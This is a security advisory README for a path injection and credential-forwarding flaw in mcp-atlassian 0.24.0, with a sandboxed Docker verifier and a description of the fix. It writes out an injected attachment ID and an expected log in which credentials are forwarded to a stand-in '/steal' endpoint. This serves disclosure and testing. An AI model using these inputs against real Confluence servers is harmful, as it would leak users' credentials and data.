# mcp-atlassian Confluence attachment_id path injection and cross-origin credential forwarding

**vulnz-6938** · signal [`/v/6938`](https://vulnz.watch/v/6938)
**CVE-2026-152952** · CVSS 9.6 (CNA: vulncheck, CWE-74) · bug class: SSRF / authenticated path injection

| | version |
|---|---|
| vulnerable | mcp-atlassian **0.24.0** |
| fixed | mcp-atlassian **0.24.1** |
| fix commit | `d8afd59fc3a51bd8ad0c925f6e7bf1cf1c3dbac7` — *fix(server): confine tool file paths to an explicit directory* |
| releases | <https://github.com/sooperset/mcp-atlassian/releases/tag/v0.24.1> |

`confluence_download_attachment` interpolates the caller-supplied
`attachment_id` directly into an authenticated Confluence REST URL.  In 0.24.0
the value is not validated, so `att123/../../user/current` makes the server
issue a credentialed GET to `/rest/api/user/current` instead of an attachment
endpoint.  The same code path follows the `_links.download` URL returned by the
Confluence API without checking its origin, so a download link naming another
origin causes the Confluence session (with its Basic/PAT credentials) to fetch
that URL.

0.24.1 adds `validate_attachment_id()` (`^(att)?\d+$`, also enforced as the MCP
`pattern`), calls it before any request, and adds `_ensure_same_origin()` to the
attachment fetch/download paths.

## Run

```sh
./verify.sh            # human-readable log; writes result.json
./verify.sh --json     # same, then prints result.json
```

Requires Docker and Python 3.  The verifier builds the pinned image, runs it
with `--network=none`, exercises mcp-atlassian 0.24.0 and 0.24.1 in the same
container, and re-checks every observation.  No host network, no mounts, no
privileged mode.

Expected (abridged; `result.json` and `expected/` are authoritative):

```
vulnerable 0.24.0
  case_a attachment_id=att123/../../user/current
    request path=/rest/api/user/current  authorization_expected=true
  case_b _links.download=http://127.0.0.1:<other-port>/steal
    attacker request path=/steal  authorization_expected=true
    tool returned EmbeddedResource with the attacker payload

fixed 0.24.1
  case_a requests=[]  error="Invalid attachment ID ..."
  case_b attacker_requests=[]  error="Failed to download attachment att123"
```

## Files

```text
Dockerfile                          pinned Python 3.12 + both PyPI wheels by hash
requirements.lock                   frozen transitive dependency set
requirements-mcp240.txt             0.24.0 wheel hash
requirements-mcp241.txt             0.24.1 wheel hash
harness.py                          imports the selected release and drives the real tool
poc.py                              runs harness.py under both PYTHONPATH trees
verify.sh                           independent assertions -> result.json
fix-confluence-attachment-id.patch  v0.24.0..v0.24.1 diff for the two changed files
expected/                           captured vulnerable/fixed observations + pinned digest
```

## Safety

`verify.sh` runs the image with `--network=none`; `harness.py` only starts two
`127.0.0.1` listeners.  The credential and payload are synthetic.  Nothing is
downloaded or executed from an untrusted source at runtime beyond the pinned
PyPI wheels.
